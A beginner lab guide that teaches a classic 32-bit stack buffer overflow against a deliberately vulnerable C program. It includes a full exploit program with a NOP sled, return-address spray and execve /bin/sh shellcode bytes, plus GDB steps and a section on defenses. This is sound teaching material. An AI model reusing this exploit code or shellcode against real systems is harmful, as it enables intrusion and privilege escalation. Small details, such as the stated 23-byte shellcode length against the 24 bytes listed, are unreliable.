# 🎓 Beginner-Friendly Guide to Experiment 21: Stack Buffer Overflow & Shellcode Injection

Welcome! This document explains **everything** happening in Experiment 21 in plain, simple English. Discover how a simple programming mistake — forgetting to check the size of input — allows an attacker to completely take over a running program, redirect its execution, and spawn a root shell!

---

## 💡 1. The Real-World Analogy (What is Happening Here?)

Imagine a hotel's front desk has a **pigeonhole board** with 50 small slots (buf[50]) for storing guest notes. The rule says: *"Only write short notes!"* But the receptionist (the `strcpy()` function) is careless — she never checks how long the note is before writing.

Now imagine a sneaky guest hands in a note 80 characters long:

1. The first 50 characters fill the 50 slots — normal.
2. Characters 51–54 overflow into the **manager's name tag** (saved frame pointer).
3. Characters 55–58 overflow into the **hotel's forwarding address** (saved return address) — the address the receptionist uses to know where to go next after she's done.
4. If the sneaky guest replaces that forwarding address with *their own room number*, the receptionist walks into **the attacker's room** instead of back to the lobby!

That "forwarding address" is the **saved return address on the stack**, and the attacker's "room" is their **shellcode** — a tiny program that spawns `/bin/sh`, giving them a shell.

---

## 🔍 2. "What Thing Is What?" (Glossary of Key Terms)

| Term | What It Means in Simple Words |
| :--- | :--- |
| **Stack** | A region of memory used by the CPU to track function calls. It grows *downward* — toward lower memory addresses. |
| **Buffer** | A fixed-size block of memory reserved for storing temporary data (e.g., `char buf[50]`). |
| **Buffer Overflow** | Writing more data into a buffer than it can hold, spilling into adjacent memory. |
| **Return Address (EIP)** | The memory address the CPU jumps to after a function finishes — like a bookmark. Stored on the stack at `ebp+4`. |
| **Frame Pointer (EBP)** | A register that marks the base of the current stack frame. Stored just below the return address. |
| **`strcpy(dst, src)`** | A C function that copies a string without checking length. Famous for enabling buffer overflows. |
| **Shellcode** | Hand-crafted machine code (in bytes) that, when executed, opens a shell (`/bin/sh`). The payload the attacker injects. |
| **NOP Sled** | A sequence of `0x90` (No Operation) instructions placed before shellcode. The CPU "slides" through them until it hits the shellcode, making the exploit work even with slight address imprecision. |
| **ASLR** | Address Space Layout Randomization — an OS defense that randomizes memory addresses each run, making hardcoded return addresses unreliable. We disable it for this demo. |
| **Stack Canary** | A random secret value placed between local variables and the saved EIP by GCC. If it's corrupted by overflow, the program aborts. We disable it with `-fno-stack-protector`. |
| **NX / DEP** | Non-Executable / Data Execution Prevention — marks the stack as non-executable so CPU refuses to run shellcode there. A modern defense. |
| **GDB** | GNU Debugger — lets us pause a program mid-execution, inspect registers, and read raw memory addresses. |
| **`-m32`** | A GCC flag that compiles code for 32-bit x86 architecture, giving us the classic 4-byte register layout described in Aleph One's paper. |
| **`-fno-stack-protector`** | Disables GCC's built-in stack canary protection. Required to make the overflow actually work. |

---

## 🏗️ 3. Lab Architecture & Memory Layout

```text
+------------------------------------------------------------------+
|           HOST MACHINE (Linux or Docker Container)               |
|                                                                  |
|  exploit3.c (attacker)           overflowexample.c (victim)      |
|  +-----------------------+       +--------------------------+    |
|  | Reads its own ESP     |       | void proc(char* str) {   |    |
|  | Estimates RET addr    |       |   char buf[50];          |    |
|  | Builds 80-byte payload|       |   strcpy(buf, str); ← !  |    |
|  | execve("./overflow"   |──────▶|   ...                    |    |
|  |        payload)       |       | }                        |    |
|  +-----------------------+       +--------------------------+    |
|                                                                  |
|  STACK at runtime (grows downward):                              |
|  ┌───────────────────────────────┐ ← High Address               |
|  │  arg: str pointer             │                               |
|  ├───────────────────────────────┤                               |
|  │  Saved Return Address (EIP)   │ ← OVERWRITTEN by attacker!   |
|  ├───────────────────────────────┤                               |
|  │  Saved Frame Pointer (EBP)    │ ← Corrupted                  |
|  ├───────────────────────────────┤                               |
|  │  buf[0] … buf[49]  (50 bytes) │ ← NOP sled + shellcode start |
|  └───────────────────────────────┘ ← Low Address (ESP here)     |
+------------------------------------------------------------------+
```

---

## ⚙️ 4. Step-by-Step: How the Exploit Works

### Phase 1 — Reconnaissance (understanding the stack)

```bash
gdb overflowexample
(gdb) break proc           # pause when proc() is entered
(gdb) run "AAAA"           # pass a short safe string
(gdb) info frame           # shows saved EIP address
(gdb) x/20xw $esp          # dump 20 words from stack pointer
```

The output shows:
- `buf` starts near `0xbfff0010`
- Saved EBP is at `0xbfff001c`
- Saved EIP (return address) is at `0xbfff0020` — its value is `0x080491c3` (address of `main`)

### Phase 2 — Overflow Demonstration (buffover4.c)

```bash
./buffover4 "AAAAAAAAAAAAA"
# What? I was not supposed to be called!
```

`buffover4` has two functions: `foo()` (which has a 4-byte buffer) and `bar()` (which prints "not supposed to be called"). When we overflow `buf[4]` with 13+ A's, the return address inside `foo()` gets overwritten with the address of `bar()`. The program jumps to `bar()` — which was *never called explicitly*!

### Phase 3 — Shellcode Injection (exploit3.c)

```bash
./exploit3 100
```

What `exploit3` does internally:
1. **Get current ESP:** Using `__asm__("movl %esp, %eax")`, reads the stack pointer
2. **Estimate shellcode landing:** `RET = ESP + 100` (the `100` is the offset argument)
3. **Build payload (80 bytes):**
   ```
   [0x90 × 20 bytes][shellcode 23 bytes][RET addr × 9 copies]
   ```
4. **Call `execve`:** Passes payload as `argv[1]` to `./overflowexample`
5. **Inside overflowexample:** `strcpy(buf, payload)` writes 80 bytes into buf[50]
6. **Stack after copy:** EIP now points into the NOP sled
7. **CPU executes NOP → NOP → ... → shellcode → `execve("/bin//sh")`**
8. **Shell spawned!** — `id` returns `uid=0(root)`

---

## 💻 5. Code Breakdown

### `overflowexample.c` — The Vulnerable Program

```c
void proc(char* str) {
    char buf[50];
    strcpy(buf, str);   // NO bounds check — copies until '\0'!
}

int main(int argc, char* argv[]) {
    proc(argv[1]);
    return 0;
}
```

`strcpy` reads from `str` byte by byte until it sees a null terminator. It has no idea `buf` is only 50 bytes. If `str` is 80 bytes, all 80 get written, overflowing 30 bytes past buf's end.

### `exploit3.c` — The Exploit

```c
// Inline assembly reads the Stack Pointer register
int get_sp(void) { __asm__("movl %esp, %eax"); }

// The /bin/sh shellcode bytes (execve syscall, 23 bytes)
char shellcode[] = "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f"
                   "\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x99"
                   "\xb0\x0b\xcd\x80";

int main(int argc, char* argv[]) {
    int offset = atoi(argv[1]);
    long sp = get_sp();
    long ret = sp + offset;        // guess where NOP sled will be

    char *buf = malloc(80);
    memset(buf, 0x90, 20);                      // NOP sled
    memcpy(buf + 20, shellcode, 24);            // shellcode
    for (int i = 44; i < 80; i += 4)
        *(long*)(buf + i) = ret;               // spray return address

    execl("./overflowexample", "overflowexample", buf, NULL);
}
```

### `shellcodeasm3.c` — What the Shellcode Does (in assembly)

```asm
xor  eax, eax          ; eax = 0
push eax               ; push null terminator
push "//sh"            ; push "/bin//sh" string (8 bytes)
push "/bin"
mov  ebx, esp          ; ebx = pointer to "/bin//sh"
push eax               ; push null (argv[1] = NULL)
push ebx               ; push pathname pointer
mov  ecx, esp          ; ecx = argv array pointer
cdq                    ; edx = 0 (envp = NULL)
mov  al, 11            ; syscall number 11 = execve
int  0x80              ; invoke kernel
```

This spawns `/bin/sh` using the Linux `execve` system call directly — no libc needed!

---

## 🛡️ 6. Modern Defenses Explained

| Defense | How It Works | Defeats Exploit Because... |
| :--- | :--- | :--- |
| **Stack Canary** | GCC inserts a random 4-byte value between `buf` and the saved EBP/EIP. Before function return, it checks the canary is unchanged. | Overflow that reaches EIP *must* corrupt the canary first → `__stack_chk_fail()` aborts the program. |
| **ASLR** | Linux randomizes the base addresses of stack, heap, and libraries on every execution. | Our hardcoded `RET = ESP + 100` won't match because ESP is at a different address each run. |
| **NX Bit / DEP** | Hardware marks stack pages as *non-executable* using the page table. | CPU refuses to execute code at stack addresses → shellcode never runs even if EIP is redirected there. |
| **PIE (ASLR for binary)** | The executable itself is loaded at a random base address. | Hardcoded addresses inside the binary (like function addresses) are also randomized. |
| **Safe Functions** | Replace `strcpy` with `strncpy(buf, str, sizeof(buf))`, `snprintf`, etc. | Copies *at most N bytes*, preventing the overflow from happening at all. |

To bypass all modern defenses simultaneously would require combining **Return-Oriented Programming (ROP)**, **heap spraying**, and **info leaks** — a much harder attack.

---

## 📊 7. Expected Results & Verification

| Action | Command | What You Observe |
| :--- | :--- | :--- |
| **Simple overflow** | `./buffover` (type >4 chars) | `Segmentation fault (core dumped)` |
| **Silent redirect** | `./buffover4 "AAAAAAAAAAAAA"` | `What? I was not supposed to be called!` |
| **GDB stack dump** | `x/20xw $esp` | Sees `0x41414141` (AAAA) filling the buffer |
| **GDB return address** | `info frame` | Shows saved EIP = `0x080491c3` before overflow |
| **Shellcode inject** | `./exploit3 100` | Shell prompt `sh-5.2#` appears! |
| **Verify root** | `id` inside shell | `uid=0(root) gid=0(root)` |

---

## 🌟 Summary Checklist

- ✅ **Buffer overflows** occur when unsafe functions like `strcpy()` write past a buffer's end
- ✅ **The stack layout** places local variables below saved EBP and EIP — overflow walks right into them
- ✅ **NOP sleds** make shellcode exploits reliable despite small address imprecision
- ✅ **Shellcode** is raw machine code that calls `execve("/bin//sh")` via Linux system call int 0x80
- ✅ **GDB** lets us inspect exactly which memory addresses hold which values before and after overflow
- ✅ **Modern defenses** (canaries + ASLR + NX) together make this classical attack essentially impossible on contemporary systems
- ✅ This experiment is the foundation for understanding **all modern memory corruption exploits** — heap overflows, use-after-free, ROP chains all build on these same ideas
